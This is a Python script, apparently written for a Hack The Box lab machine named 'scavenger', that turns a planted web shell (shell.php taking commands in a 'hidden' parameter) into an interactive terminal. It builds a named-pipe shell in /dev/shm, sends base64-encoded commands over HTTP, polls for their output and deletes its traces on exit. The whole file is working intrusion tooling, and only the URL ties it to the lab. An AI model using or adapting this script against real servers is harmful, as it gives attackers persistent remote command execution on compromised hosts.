#!/usr/bin/env python3

import base64
import random
import requests
import threading
import time
from cmd import Cmd


class Term(Cmd):
    prompt = "scavenger> "

    def __init__(self):
        Cmd.__init__(self)
        session = random.randrange(10000, 99999)
        self.interval = 0.5
        print(f"[*] Session ID: {session}")
        self.stdin = f"/dev/shm/input.{session}"
        self.stdout = f"/dev/shm/output.{session}"

        print("[*] Setting up fifo shell on target")
        self.run_raw_command(
            f"mkfifo {self.stdin}; tail -f {self.stdin} | /bin/sh 2>&1 > {self.stdout}",
            timeout=0.1,
        )

        thread = threading.Thread(target=self.ReadThread, args=())
        thread.daemon = True
        thread.start()

    def ReadThread(self):
        print("[+] Read Thread starting")
        GetOutput = f"""/bin/cat {self.stdout}"""
        ClearOutput = f"""echo -n "" > {self.stdout}"""

        while True:
            result = self.run_raw_command(GetOutput)
            if result:
                print(result)
                self.run_raw_command(ClearOutput)
            time.sleep(self.interval)

    def do_toggle_prompt(self, args):
        if self.prompt == "":
            self.prompt = "scavenger> "
        else:
            self.prompt = ""

    def default(self, args):
        b64cmd = base64.b64encode(f"{args.rstrip()}\n".encode("utf-8")).decode("utf-8")
        stage_cmd = f"echo {b64cmd} | base64 -d > {self.stdin}"
        self.run_raw_command(stage_cmd)
        time.sleep(self.interval * 1.1)

    def run_raw_command(self, cmd, timeout=50):
        try:
            return requests.get(
                "http://sec03.rentahacker.htb/shell.php",
                params={"hidden": cmd},
                timeout=timeout,
            ).text
        except requests.exceptions.ReadTimeout:
            pass


term = Term()
try:
    term.cmdloop()
except KeyboardInterrupt:
    term.run_raw_command("rm /dev/shm/output*i /dev/shm/input*")
    print()
